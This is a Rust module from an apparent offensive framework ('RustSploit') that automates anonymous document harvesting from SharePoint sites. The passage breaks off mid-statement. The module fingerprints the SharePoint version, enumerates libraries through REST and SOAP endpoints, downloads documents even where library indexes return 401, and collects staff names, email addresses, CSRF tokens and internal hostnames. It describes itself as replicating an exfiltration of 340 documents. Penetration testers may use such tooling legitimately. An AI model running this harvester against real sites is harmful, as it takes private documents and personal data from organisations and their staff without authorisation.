//! SharePoint Anonymous Document Harvester
//!
//! Automates anonymous document harvesting from SharePoint sites. Replicates
//! the technique that exfiltrated 340 documents (136.7 MB) anonymously from
//! 6 document libraries even though the library index returned 401.
//!
//! Phases:
//!   1. Detect SharePoint version (headers, _api, _vti_pvt, SOAP)
//!   2. Enumerate document libraries (common paths, _api/web/lists, SOAP)
//!   3. Harvest accessible documents (link scraping, URL patterns)
//!   4. Extract metadata (staff names, emails, CSRF tokens, internal hosts)
//!   5. SOAP information gathering (unauthenticated operations)

use anyhow::{Context, Result};
use colored::Colorize;
use std::time::Duration;

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::{
    build_http_client, cfg_prompt_default, cfg_prompt_output_file, cfg_prompt_port,
    cfg_prompt_yes_no, normalize_target,
};

/// Common SharePoint document library paths to probe.
const LIBRARY_PATHS: &[&str] = &[
    "/Quotations/",
    "/Tenders/",
    "/Vacancies/",
    "/Notices/",
    "/Documents/",
    "/Award%20List/",
    "/Shared%20Documents/",
    "/SiteAssets/",
    "/Pages/",
];

/// Document file extensions we look for in link scraping.
const DOC_EXTENSIONS: &[&str] = &[".pdf", ".docx", ".xlsx", ".pptx", ".doc", ".xls", ".ppt"];

/// SOAP envelope template for GetSiteAndWeb.
const SOAP_GET_SITE_AND_WEB: &str = r#"<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
               xmlns:xsd="http://www.w3.org/2001/XMLSchema"
               xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetSiteAndWeb xmlns="http://schemas.microsoft.com/sharepoint/soap/">
      <strUrl>{url}</strUrl>
    </GetSiteAndWeb>
  </soap:Body>
</soap:Envelope>"#;

/// SOAP envelope template for GetSiteUrl.
const SOAP_GET_SITE_URL: &str = r#"<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
               xmlns:xsd="http://www.w3.org/2001/XMLSchema"
               xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetSiteUrl xmlns="http://schemas.microsoft.com/sharepoint/soap/">
      <Url>{url}</Url>
    </GetSiteUrl>
  </soap:Body>
</soap:Envelope>"#;

/// SOAP envelope template for WebUrlFromPageUrl.
const SOAP_WEB_URL_FROM_PAGE: &str = r#"<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
               xmlns:xsd="http://www.w3.org/2001/XMLSchema"
               xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <WebUrlFromPageUrl xmlns="http://schemas.microsoft.com/sharepoint/soap/">
      <pageUrl>{url}</pageUrl>
    </WebUrlFromPageUrl>
  </soap:Body>
</soap:Envelope>"#;

/// SOAP envelope for Authentication.asmx Mode.
const SOAP_AUTH_MODE: &str = r#"<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
               xmlns:xsd="http://www.w3.org/2001/XMLSchema"
               xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <Mode xmlns="http://schemas.microsoft.com/sharepoint/soap/" />
  </soap:Body>
</soap:Envelope>"#;

/// SOAP envelope template for sitedata.asmx GetList.
const SOAP_GET_LIST: &str = r#"<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
               xmlns:xsd="http://www.w3.org/2001/XMLSchema"
               xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetList xmlns="http://schemas.microsoft.com/sharepoint/soap/">
      <strListName>{list_name}</strListName>
    </GetList>
  </soap:Body>
</soap:Envelope>"#;

fn banner() {
    if crate::utils::is_batch_mode() {
        return;
    }
    crate::mprintln!(
        "{}",
        "╔══════════════════════════════════════════════════════════════╗".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   SharePoint Anonymous Document Harvester                    ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Enumerate & harvest docs from unauth SharePoint access    ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "╚══════════════════════════════════════════════════════════════╝".cyan()
    );
    crate::mprintln!();
}

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "SharePoint Anonymous Document Harvester".to_string(),
        description:
            "Automates anonymous document harvesting from SharePoint sites. Detects SharePoint \
             version, enumerates document libraries, harvests accessible documents even when \
             library indexes return 401, extracts metadata (staff names, emails, CSRF tokens, \
             internal hostnames), and performs unauthenticated SOAP information gathering."
                .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![
            "https://www.yourpentest.co.uk/blog/sharepoint-anonymous-access/".to_string(),
            "https://learn.microsoft.com/en-us/sharepoint/change-external-sharing-site".to_string(),
            "https://www.blackhillsinfosec.com/spoiling-sharepoint/".to_string(),
            "https://github.com/nyxgeek/o365recon".to_string(),
        ],
        disclosure_date: None,
        rank: ModuleRank::Excellent,
        default_port: Some(443),
    }
}

/// Build the base URL with scheme from target and port (IPv6-safe).
fn build_base_url(target: &str, port: u16, use_tls: bool) -> String {
    let scheme = if use_tls { "https" } else { "http" };
    crate::utils::sanitize::build_base_url(scheme, target, port)
}

/// Extract document links from HTML content.
fn extract_doc_links(html: &str, base_url: &str) -> Vec<String> {
    let mut links = Vec::new();
    for (attr_prefix, quote) in [("href=\"", '"'), ("href='", '\'')] {
        for cap in html.split(attr_prefix).skip(1) {
            let Some(end) = cap.find(quote) else {
                continue;
            };
            let Some(href) = cap.get(..end) else {
                continue;
            };
            let lower = href.to_lowercase();
            if DOC_EXTENSIONS.iter().any(|ext| lower.ends_with(ext)) {
                let full_url = if href.starts_with("http://") || href.starts_with("https://") {
                    href.to_string()
                } else if href.starts_with('/') {
                    format!("{}{}", base_url, href)
                } else {
                    format!("{}/{}", base_url, href)
                };
                if !links.contains(&full_url) {
                    links.push(full_url);
                }
            }
        }
    }
    links
}

/// Extract email addresses from text content.
fn extract_emails(text: &str) -> Vec<String> {
    let mut emails = Vec::new();
    for word in text.split_whitespace() {
        let cleaned = word.trim_matches(|c: char| {
            !c.is_alphanumeric() && c != '@' && c != '.' && c != '-' && c != '_'
        });
        if let Some((local, domain)) = cleaned.split_once('@')
            && !local.is_empty()
            && !domain.contains('@')
            && domain.contains('.')
            && !emails.iter().any(|e| e == cleaned)
        {
            emails.push(cleaned.to_string());
        }
    }
    emails
}

/// Extract Form Digest (CSRF) tokens from page source.
fn extract_form_digest(html: &str) -> Vec<String> {
    let mut digests = Vec::new();
    // Look for __REQUESTDIGEST or formDigestValue
    for pattern in &[
        "__REQUESTDIGEST\" value=\"",
        "formDigestValue\":\"",
        "FormDigestValue\":\"",
    ] {
        for cap in html.split(pattern).skip(1) {
            if let Some(end) = cap.find('"')
                && let Some(token) = cap.get(..end)
                && !token.is_empty()
                && !digests.iter().any(|d| d == token)
            {
                digests.push(token.to_string());
            }
        }
    }
    // Also look for input hidden with name="__REQUESTDIGEST" (UTF-8 char-safe slice)
    if let Some(idx) = html.find("name=\"__REQUESTDIGEST\"")
        && let Some(rest) = html.get(idx..)
    {
        let snippet: String = rest.chars().take(300).collect();
        if let Some(val_start) = snippet.find("value=\"")
            && let Some(after) = snippet.get(val_start + 7..)
            && let Some(end) = after.find('"')
            && let Some(token) = after.get(..end)
            && !token.is_empty()
            && !digests.iter().any(|d| d == token)
        {
            digests.push(token.to_string());
        }
    }
    digests
}

/// Extract internal hostnames from page content (JS/CSS references, etc.).
fn extract_internal_hostnames(text: &str) -> Vec<String> {
    let mut hostnames = Vec::new();
    // Look for patterns like //hostname/ or http://hostname/ in internal references
    let prefixes = &["//", "http://", "https://"];
    for prefix in prefixes {
        for cap in text.split(prefix).skip(1) {
            // Get the hostname portion (up to / or " or ' or space)
            let end = cap
                .find(['/', '"', '\'', ' ', '>', '\\'])
                .unwrap_or(cap.len());
            let Some(hostname) = cap.get(..end) else {
                continue;
            };
            // Filter for internal-looking hostnames (contain dots, not public CDNs)
            if hostname.contains('.')
                && !hostname.is_empty()
                && hostname.len() < 100
                && !hostname.contains(' ')
                && !is_common_cdn(hostname)
                && looks_internal(hostname)
                && !hostnames.contains(&hostname.to_string())
            {
                hostnames.push(hostname.to_string());
            }
        }
    }
    hostnames
}

/// Check if a hostname is a common CDN/external service (not interesting).
fn is_common_cdn(host: &str) -> bool {
    let cdns = &[
        "googleapis.com",
        "gstatic.com",
        "cloudflare.com",
        "jquery.com",
        "bootstrapcdn.com",
        "cdnjs.cloudflare.com",
        "maxcdn.com",
        "fontawesome.com",
        "google.com",
        "microsoft.com",
        "azure.com",
        "sharepoint.com",
        "office.com",
        "office365.com",
        "microsoftonline.com",
        "akamai.net",
        "akamaized.net",
        "cloudfront.net",
        "amazonaws.com",
    ];
    let lower = host.to_lowercase();
    cdns.iter().any(|cdn| lower.ends_with(cdn) || lower == *cdn)
}

/// Heuristic: does this hostname look internal?
fn looks_internal(host: &str) -> bool {
    let lower = host.to_lowercase();
    // Internal indicators: .local, .internal, .corp, .lan, short names, RFC1918 patterns
    let internal_suffixes = &[".local", ".internal", ".corp", ".lan", ".intranet", ".ad"];
    if internal_suffixes.iter().any(|s| lower.ends_with(s)) {
        return true;
    }
    // Non-public TLDs or single-label names with dots (e.g. server01.dept)
    if let Some((_, tld)) = lower.split_once('.')
        && !tld.contains('.')
        && tld.len() <= 4
        && !["com", "org", "net", "edu", "gov", "io"].contains(&tld)
    {
        return true;
    }
    // Names that look like internal servers
    let internal_patterns = &[
        "srv",
        "server",
        "dc",
        "fs",
        "app",
        "web",
        "db",
        "mail",
        "exchange",
        "sp",
        "sharepoint",
    ];
    internal_patterns.iter().any(|p| lower.contains(p)) && !lower.ends_with(".com")
}

/// Extract potential staff names from document metadata hints in HTML.
fn extract_staff_names(text: &str) -> Vec<String> {
    let mut names = Vec::new();
    // Look for common SharePoint metadata patterns
    let patterns = &[
        "author\":",
        "Author\":",
        "Editor\":",
        "editor\":",
        "Created By\":",
        "Modified By\":",
        "ows_Author\":",
        "\"Author\":\"",
        "\"Editor\":\"",
    ];
    for pattern in patterns {
        for cap in text.split(pattern).skip(1) {
            // Extract the value
            let start = cap.find(|c: char| c.is_alphabetic()).unwrap_or(0);
            let Some(after) = cap.get(start..) else {
                continue;
            };
            let fallback: String;
            let slice = if let Some(end) = after.find(['"', '<', ',', '}']) {
                after.get(..end).unwrap_or("")
            } else {
                fallback = after.chars().take(60).collect();
                fallback.as_str()
            };
            let name = slice.trim();
            if !name.is_empty()
                && name.len() > 2
                && name.len() < 60
                && name.contains(' ')
                && !name.contains('\\')
                && !name.contains('/')
                && !names.iter().any(|n| n == name)
            {
                names.push(name.to_string());
            }
        }
    }
    names
}

/// Sanitize a server-supplied filename for local download: basename only,
/// query/fragment stripped, path separators and control/unsafe characters
/// neutralized, `.`/`..`/empty rejected. A hostile server URL such as
/// `../../etc/cron.d/x` must never escape the output directory.
fn sanitize_download_filename(raw_url_or_name: &str) -> Option<String> {
    let last_segment = raw_url_or_name.rsplit('/').next().unwrap_or("");
    let last_segment = last_segment.rsplit('\\').next().unwrap_or(last_segment);
    let name_part = last_segment
        .split(['?', '#'])
        .next()
        .unwrap_or("")
        .replace("%20", "_");
    if name_part.is_empty() || name_part == "." || name_part == ".." {
        return None;
    }
    let cleaned: String = name_part
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_') {
                c
            } else {
                '_'
            }
        })
        .collect();
    let cleaned = cleaned.trim_matches('.').to_string();
    if cleaned.is_empty() || cleaned == "." || cleaned == ".." {
        None
    } else {
        Some(cleaned)
    }
}

/// Read an HTTP response body with the framework size cap, logging any error
/// at debug level instead of silently dropping it.
async fn read_body_or_debug(resp: reqwest::Response, label: &str) -> Option<String> {
    match crate::utils::network::read_http_body_text_capped(
        resp,
        crate::utils::safe_io::DEFAULT_BODY_CAP,
    )
    .await
    {
        Ok(b) => Some(b),
        Err(e) => {
            tracing::debug!("SharePoint {label} body read failed: {e}");
            None
        }
    }
}

/// Convert a byte count to MiB without lossy integer-to-float `as` casts.
fn bytes_to_mib(bytes: u64) -> f64 {
    match u32::try_from(bytes) {
        Ok(b) => f64::from(b) / 1_048_576.0,
        Err(e) => {
            tracing::trace!("byte count exceeds u32 ({e}), scaling via KiB");
            f64::from(u32::try_from(bytes / 1024).unwrap_or(u32::MAX)) / 1024.0
        }
    }
}

/// Scrub untrusted values and append any non-empty unique entries to `dest`.
fn push_scrubbed_unique(dest: &mut Vec<String>, items: Vec<String>) {
    for item in items {
        let safe = crate::utils::sanitize::scrub_stored_text(&item);
        if !safe.is_empty() && !dest.contains(&safe) {
            dest.push(safe);
        }
    }
}

/// Extract emails, staff names, CSRF digests, and internal hostnames from a page.
fn collect_page_metadata(
    body: &str,
    all_emails: &mut Vec<String>,
    all_names: &mut Vec<String>,
    all_digests: &mut Vec<String>,
    all_hostnames: &mut Vec<String>,
) {
    push_scrubbed_unique(all_emails, extract_emails(body));
    push_scrubbed_unique(all_names, extract_staff_names(body));
    push_scrubbed_unique(all_digests, extract_form_digest(body));
    push_scrubbed_unique(all_hostnames, extract_internal_hostnames(body));
}

/// Return true if the final URL after redirects looks like an authentication portal.
fn is_likely_login_redirect(resp: &reqwest::Response) -> bool {
    let final_url = resp.url().as_str().to_lowercase();
    final_url.contains("authenticate.aspx")
        || final_url.contains("login.microsoftonline.com")
        || final_url.contains("/_login/")
}

/// Return true if the response declares an HTML content type.
fn is_html_response(resp: &reqwest::Response) -> bool {
    crate::utils::header_string(resp.headers(), "content-type")
        .to_lowercase()
        .contains("text/html")
}

/// Escape characters that are special in XML element text.
fn xml_escape(input: &str) -> String {
    input
        .replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
}

/// Join `filename` under `output_dir`, never overwriting: if the target
/// exists, suffix ` (1)`, ` (2)`, ... before the extension.
async fn unique_download_path(output_dir: &str, filename: &str) -> std::path::PathBuf {
    let dir = std::path::Path::new(output_dir);
    let candidate = dir.join(filename);
    match tokio::fs::try_exists(&candidate).await {
        Ok(false) => return candidate,
        Ok(true) => {}
        Err(e) => {
            tracing::debug!("try_exists failed for {}: {e}", candidate.display());
            return candidate;
        }
    }
    let stem = std::path::Path::new(filename)
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or("download");
    let ext = std::path::Path::new(filename)
        .extension()
        .and_then(|s| s.to_str())
        .unwrap_or("");
    for n in 1..1000u32 {
        let name = if ext.is_empty() {
            format!("{stem} ({n})")
        } else {
            format!("{stem} ({n}).{ext}")
        };
        let candidate = dir.join(name);
        match tokio::fs::try_exists(&candidate).await {
            Ok(false) => return candidate,
            Ok(true) => {}
            Err(e) => {
                tracing::debug!("try_exists failed for {}: {e}", candidate.display());
                return candidate;
            }
        }
    }
    dir.join(filename)
}

/// Download a discovered SharePoint document and write it safely to `output_dir`.
/// Returns the actual downloaded byte count on success.
async fn download_document(
    client: &reqwest::Client,
    url: &str,
    raw_name: &str,
    output_dir: &str,
) -> Option<u64> {
    let safe_url = crate::utils::sanitize::scrub_stored_text(url);
    let dl_resp = match client.get(url).send().await {
        Ok(r) => r,
        Err(e) => {
            crate::meprintln!("    [!] Download GET for {} failed: {}", safe_url, e);
            return None;
        }
    };
    if !dl_resp.status().is_success() {
        crate::meprintln!(
            "    [!] Download GET for {} returned HTTP {} — skipped",
            safe_url,
            dl_resp.status()
        );
        return None;
    }
    if is_likely_login_redirect(&dl_resp) || is_html_response(&dl_resp) {
        crate::meprintln!(
            "    [!] Download GET for {} returned HTML/login response — skipped",
            safe_url
        );
        return None;
    }
    let Some(filename) = sanitize_download_filename(raw_name) else {
        crate::meprintln!(
            "    [!] Skipping download with unsafe filename from {}",
            safe_url
        );
        return None;
    };
    let filepath = unique_download_path(output_dir, &filename).await;
    match crate::utils::safe_io::read_http_body_capped(
        dl_resp,
        crate::utils::safe_io::DEFAULT_BODY_CAP,
    )
    .await
    {
        Ok(bytes) => {
            let actual_len = u64::try_from(bytes.len()).unwrap_or(u64::MAX);
            if let Err(e) = crate::utils::persistence::atomic_write(&filepath, &bytes).await {
                crate::meprintln!("    [!] Write error for {}: {}", filepath.display(), e);
                None
            } else {
                crate::mprintln!(
                    "{}",
                    format!(
                        "    [+] Saved: {} ({} bytes)",
                        filepath.display(),
                        bytes.len()
                    )
                    .green()
                );
                Some(actual_len)
            }
        }
        Err(e) => {
            crate::meprintln!("    [!] Download body read failed for {}: {}", safe_url, e);
            None
        }
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("sharepoint_doc_harvest requires a single-host target")?;
    banner();

    // --- Configuration prompts ---
    let normalized = normalize_target(target)?;
    let port = cfg_prompt_port("port", "Target port", 443).await?;
    let use_tls = cfg_prompt_yes_no("tls", "Use TLS (HTTPS)?", port == 443).await?;
    let base_url = cfg_prompt_default(
        "base_url",
        "Base URL",
        &build_base_url(&normalized, port, use_tls),
    )
    .await?;
    let download_files =
        cfg_prompt_yes_no("download", "Download accessible documents?", true).await?;
    let output_dir = if download_files {
        cfg_prompt_output_file(
            "output_dir",
            "Output directory for harvested files",
            "sp_harvest_output",
        )
        .await?
    } else {
        String::new()
    };
    if ctx.prompt_only {
        return Ok(ModuleOutcome::ok());
    }
    let base_url = base_url.trim_end_matches('/').to_string();
    let escaped_base_url = xml_escape(&base_url);
    let timeout_secs: u64 = 15;

    let client = build_http_client(Duration::from_secs(timeout_secs))?;
    let mut outcome = ModuleOutcome::ok();
    let mut total_docs: usize = 0;
    let mut total_bytes: u64 = 0;
    let mut all_doc_urls: Vec<String> = Vec::new();
    let mut all_emails: Vec<String> = Vec::new();
    let mut all_names: Vec<String> = Vec::new();
    let mut all_hostnames: Vec<String> = Vec::new();
    let mut all_digests: Vec<String> = Vec::new();
    let mut accessible_libraries: Vec<String> = Vec::new();

    crate::mprintln!("{}", format!("[*] Target: {}", base_url).cyan());
    crate::mprintln!("{}", format!("[*] Port:   {}", port).cyan());
    crate::mprintln!();

    // ================================================================
    // PHASE 1: Detect SharePoint version
    // ================================================================
    crate::mprintln!(
        "{}",
        "[Phase 1] Detecting SharePoint version...".bold().cyan()
    );

    ctx.rate_limit(&normalized).await;
    let mut sp_version = String::new();

    // GET / and check MicrosoftSharePointTeamServices header
    match client.get(&base_url).send().await {
        Ok(resp) => {
            let val =
                crate::utils::header_string(resp.headers(), "MicrosoftSharePointTeamServices");
            if !val.is_empty() {
                let safe_val = crate::utils::sanitize::scrub_stored_text(&val);
                sp_version = safe_val.clone();
                crate::mprintln!(
                    "{}",
                    format!("[+] SharePoint version (header): {}", safe_val).green()
                );
                outcome.findings.push(Finding {
                    target: target.to_string(),
                    kind: FindingKind::Banner,
                    message: format!("SharePoint version detected: {}", safe_val),
                    data: None,
                });
            }
            // Check X-SharePointHealthScore header (indicates SP)
            let health_val = crate::utils::header_string(resp.headers(), "X-SharePointHealthScore");
            if !health_val.is_empty() {
                let safe_health = crate::utils::sanitize::scrub_stored_text(&health_val);
                crate::mprintln!(
                    "{}",
                    format!("[+] X-SharePointHealthScore: {}", safe_health).green()
                );
            }
        }
        Err(e) => {
            crate::mprintln!("{}", format!("[-] Root request failed: {}", e).red());
        }
    }

    // Try /_api/web/RegionalSettings for version info
    ctx.rate_limit(&normalized).await;
    let api_url = format!("{}/_api/web/RegionalSettings", base_url);
    match client
        .get(&api_url)
        .header("Accept", "application/json")
        .send()
        .await
    {
        Ok(resp) => {
            let status = resp.status();
            let redirected_login = is_likely_login_redirect(&resp);
            if status.is_success() && !redirected_login {
                if let Some(body) = read_body_or_debug(resp, "/_api/web/RegionalSettings").await {
                    if body.contains("RegionalSettings")
                        || body.contains("odata")
                        || body.contains("LocaleId")
                        || body.contains("TimeZone")
                    {
                        crate::mprintln!(
                            "{}",
                            format!("[+] /_api/web/RegionalSettings accessible ({})", status)
                                .green()
                        );
                        outcome.findings.push(Finding {
                            target: target.to_string(),
                            kind: FindingKind::Note,
                            message: "SharePoint REST API accessible anonymously: /_api/web/RegionalSettings".to_string(),
                            data: Some(serde_json::json!({ "status": status.as_u16() })),
                        });
                        // Extract metadata from API response
                        push_scrubbed_unique(&mut all_emails, extract_emails(&body));
                    } else {
                        crate::mprintln!(
                            "{}",
                            "[*] /_api/web/RegionalSettings returned non-REST body".dimmed()
                        );
                    }
                }
            } else {
                crate::mprintln!(
                    "{}",
                    format!("[*] /_api/web/RegionalSettings: {}", status).dimmed()
                );
            }
        }
        Err(e) => {
            crate::mprintln!(
                "{}",
                format!("[-] /_api/web/RegionalSettings error: {}", e).dimmed()
            );
        }
    }

    // Try /_vti_pvt/service.cnf for version
    ctx.rate_limit(&normalized).await;
    let vti_url = format!("{}/_vti_pvt/service.cnf", base_url);
    match client.get(&vti_url).send().await {
        Ok(resp) if resp.status().is_success() && !is_likely_login_redirect(&resp) => {
            if let Some(body) = read_body_or_debug(resp, "/_vti_pvt/service.cnf").await
                && body.contains("vti_")
            {
                crate::mprintln!("{}", "[+] /_vti_pvt/service.cnf accessible".green());
                for line in body.lines() {
                    if let Some(raw_ver) = line.strip_prefix("vti_extenderversion:") {
                        let ver = crate::utils::sanitize::scrub_stored_text(raw_ver.trim());
                        if !ver.is_empty() {
                            if sp_version.is_empty() {
                                sp_version = ver.clone();
                            }
                            crate::mprintln!(
                                "{}",
                                format!("[+] Extender version: {}", ver).green()
                            );
                            outcome.findings.push(Finding {
                                target: target.to_string(),
                                kind: FindingKind::Banner,
                                message: format!("SharePoint extender version: {}", ver),
                                data: None,
                            });
                        }
                    }
                }
            }
        }
        Ok(resp) => {
            crate::mprintln!(
                "{}",
                format!("[*] /_vti_pvt/service.cnf: {}", resp.status()).dimmed()
            );
        }
        Err(e) => {
            tracing::debug!("/_vti_pvt/service.cnf request failed: {e}");
            crate::mprintln!("{}", "[*] /_vti_pvt/service.cnf not accessible".dimmed());
        }
    }

    // SOAP: sitedata.asmx GetSiteAndWeb
    ctx.rate_limit(&normalized).await;
    let sitedata_url = format!("{}/_vti_bin/sitedata.asmx", base_url);
    let soap_body = SOAP_GET_SITE_AND_WEB.replace("{url}", &escaped_base_url);
    match client
        .post(&sitedata_url)
        .header("Content-Type", "text/xml; charset=utf-8")
        .header(
            "SOAPAction",
            "http://schemas.microsoft.com/sharepoint/soap/GetSiteAndWeb",
        )
        .body(soap_body)
        .send()
        .await
    {
        Ok(resp) => {
            let status = resp.status();
            if status.is_success() {
                if let Some(body) = read_body_or_debug(resp, "sitedata.asmx GetSiteAndWeb").await {
                    crate::mprintln!("{}", "[+] sitedata.asmx GetSiteAndWeb responded".green());
                    // Extract GUID or site info
                    if body.contains("<strSite>") || body.contains("<strWeb>") {
                        let snippet: String = body.chars().take(500).collect();
                        let safe_snippet = crate::utils::sanitize::scrub_stored_text(&snippet);
                        outcome.findings.push(Finding {
                            target: target.to_string(),
                            kind: FindingKind::Note,
                            message: "SOAP GetSiteAndWeb accessible anonymously - site collection info leaked".to_string(),
                            data: Some(serde_json::json!({
                                "endpoint": sitedata_url,
                                "response_snippet": safe_snippet
                            })),
                        });
                    }
                }
            } else {
                crate::mprintln!(
                    "{}",
                    format!("[*] sitedata.asmx GetSiteAndWeb: {}", status).dimmed()
                );
            }
        }
        Err(e) => {
            crate::mprintln!("{}", format!("[-] sitedata.asmx error: {}", e).dimmed());
        }
    }

    if sp_version.is_empty() {
        crate::mprintln!(
            "{}",
            "[!] Could not determine SharePoint version - continuing anyway".yellow()
        );
    }

    crate::mprintln!();

    // ================================================================
    // PHASE 2: Enumerate document libraries
    // ================================================================
    crate::mprintln!(
        "{}",
        "[Phase 2] Enumerating document libraries...".bold().cyan()
    );

    // Try /_api/web/lists for list enumeration
    ctx.rate_limit(&normalized).await;
    let lists_url = format!("{}/_api/web/lists", base_url);
    match client
        .get(&lists_url)
        .header("Accept", "application/json")
        .send()
        .await
    {
        Ok(resp) if resp.status().is_success() && !is_likely_login_redirect(&resp) => {
            if let Some(body) = read_body_or_debug(resp, "/_api/web/lists").await
                && (body.contains("\"Title\":")
                    || body.contains("SP.List")
                    || body.contains("odata")
                    || body.contains("<feed"))
            {
                crate::mprintln!(
                    "{}",
                    "[+] /_api/web/lists accessible - full list enumeration!"
                        .green()
                        .bold()
                );
                outcome.findings.push(Finding {
                    target: target.to_string(),
                    kind: FindingKind::Vulnerable,
                    message: "SharePoint /_api/web/lists accessible anonymously - full list enumeration possible".to_string(),
                    data: Some(serde_json::json!({ "endpoint": lists_url })),
                });
                // Extract list names from JSON
                for segment in body.split("\"Title\":\"").skip(1) {
                    if let Some(end) = segment.find('"')
                        && let Some(title) = segment.get(..end)
                    {
                        let safe_title = crate::utils::sanitize::scrub_stored_text(title);
                        crate::mprintln!("{}", format!("    [list] {}", safe_title).green());
                    }
                }
                // Also extract metadata from the response
                push_scrubbed_unique(&mut all_emails, extract_emails(&body));
            }
        }
        Ok(resp) => {
            crate::mprintln!(
                "{}",
                format!("[*] /_api/web/lists: {}", resp.status()).dimmed()
            );
        }
        Err(e) => {
            crate::mprintln!("{}", format!("[-] /_api/web/lists error: {}", e).dimmed());
        }
    }

    // Probe each common library path
    for lib_path in LIBRARY_PATHS {
        if ctx.is_cancelled() {
            break;
        }
        ctx.rate_limit(&normalized).await;

        let lib_url = format!("{}{}", base_url, lib_path);
        let allitems_url = format!("{}Forms/AllItems.aspx", lib_url);

        // Try AllItems.aspx first
        let mut lib_accessible = false;
        let mut page_content = String::new();

        match client.get(&allitems_url).send().await {
            Ok(resp) => {
                let status = resp.status();
                if status.is_success() && !is_likely_login_redirect(&resp) {
                    lib_accessible = true;
                    if let Some(body) = read_body_or_debug(resp, &allitems_url).await {
                        page_content = body;
                    }
                    crate::mprintln!(
                        "{}",
                        format!("[+] {} AllItems.aspx accessible ({})", lib_path, status).green()
                    );
                } else if status.as_u16() == 401 || status.as_u16() == 403 {
                    crate::mprintln!(
                        "{}",
                        format!(
                            "[*] {} AllItems.aspx: {} (will try direct file access)",
                            lib_path, status
                        )
                        .yellow()
                    );
                } else {
                    crate::mprintln!(
                        "{}",
                        format!("[*] {} AllItems.aspx: {}", lib_path, status).dimmed()
                    );
                }
            }
            Err(e) => {
                tracing::debug!("AllItems.aspx request failed: {e:#}");
            }
        }

        // Try the library root directly
        if !lib_accessible {
            ctx.rate_limit(&normalized).await;
            match client.get(&lib_url).send().await {
                Ok(resp) => {
                    let status = resp.status();
                    if status.is_success() && !is_likely_login_redirect(&resp) {
                        lib_accessible = true;
                        if let Some(body) = read_body_or_debug(resp, &lib_url).await {
                            page_content = body;
                        }
                        crate::mprintln!(
                            "{}",
                            format!("[+] {} root accessible ({})", lib_path, status).green()
                        );
                    }
                }
                Err(e) => {
                    tracing::debug!("SharePoint library root request failed: {e:#}");
                }
            }
        }

        if lib_accessible {
            accessible_libraries.push(lib_path.to_string());
        }

        // Extract document links and metadata from any page content we retrieved
        if !page_content.is_empty() {
            for link in extract_doc_links(&page_content, &base_url) {
                if !all_doc_urls.contains(&link) {
                    all_doc_urls.push(link);
                }
            }
            collect_page_metadata(
                &page_content,
                &mut all_emails,
                &mut all_names,
                &mut all_digests,
                &mut all_hostnames,
            );
        }

        // SOAP: Try GetList for each library
        ctx.rate_limit(&normalized).await;
        let list_name = lib_path.trim_matches('/').replace("%20", " ");
        let soap_body = SOAP_GET_LIST.replace("{list_name}", &list_name);
        match client
            .post(&sitedata_url)
            .header("Content-Type", "text/xml; charset=utf-8")
            .header(
                "SOAPAction",
                "http://schemas.microsoft.com/sharepoint/soap/GetList",
            )
            .body(soap_body)
            .send()
            .await
        {
            Ok(resp) if resp.status().is_success() => {
                if let Some(body) = read_body_or_debug(resp, "SOAP GetList").await
                    && (body.contains("<sListMetadata>") || body.contains("<GetListResult>"))
                {
                    crate::mprintln!(
                        "{}",
                        format!("[+] SOAP GetList '{}' returned data", list_name).green()
                    );
                    // Extract doc links from SOAP response
                    for link in extract_doc_links(&body, &base_url) {
                        if !all_doc_urls.contains(&link) {
                            all_doc_urls.push(link);
                        }
                    }
                    if !accessible_libraries.iter().any(|l| l == lib_path) {
                        accessible_libraries.push(lib_path.to_string());
                    }
                }
            }
            Ok(resp) => {
                tracing::debug!("SOAP GetList '{}' status: {}", list_name, resp.status());
            }
            Err(e) => {
                tracing::debug!("SOAP GetList '{}' failed: {e}", list_name);
            }
        }
    }

    crate::mprintln!();

    // ================================================================
    // PHASE 3: Harvest accessible documents
    // ================================================================
    crate::mprintln!(
        "{}",
        "[Phase 3] Harvesting accessible documents...".bold().cyan()
    );

    // Create output directory if downloading
    if download_files
        && !output_dir.is_empty()
        && let Err(e) = tokio::fs::create_dir_all(&output_dir).await
    {
        crate::mprintln!(
            "{}",
            format!("[!] Failed to create output dir: {}", e).yellow()
        );
    }

    // Attempt to access each discovered document URL
    let doc_urls_to_try = all_doc_urls.clone();
    for doc_url in &doc_urls_to_try {
        if ctx.is_cancelled() {
            break;
        }
        ctx.rate_limit(&normalized).await;

        let safe_doc_url = crate::utils::sanitize::scrub_stored_text(doc_url);
        match client.head(doc_url).send().await {
            Ok(resp) => {
                let status = resp.status();
                if status.is_success()
                    && !is_likely_login_redirect(&resp)
                    && !is_html_response(&resp)
                {
                    let content_length =
                        crate::utils::header_string(resp.headers(), "content-length")
                            .parse::<u64>()
                            .unwrap_or(0);

                    total_docs += 1;
                    total_bytes = total_bytes.saturating_add(content_length);

                    crate::mprintln!(
                        "{}",
                        format!(
                            "[+] ACCESSIBLE: {} ({} bytes)",
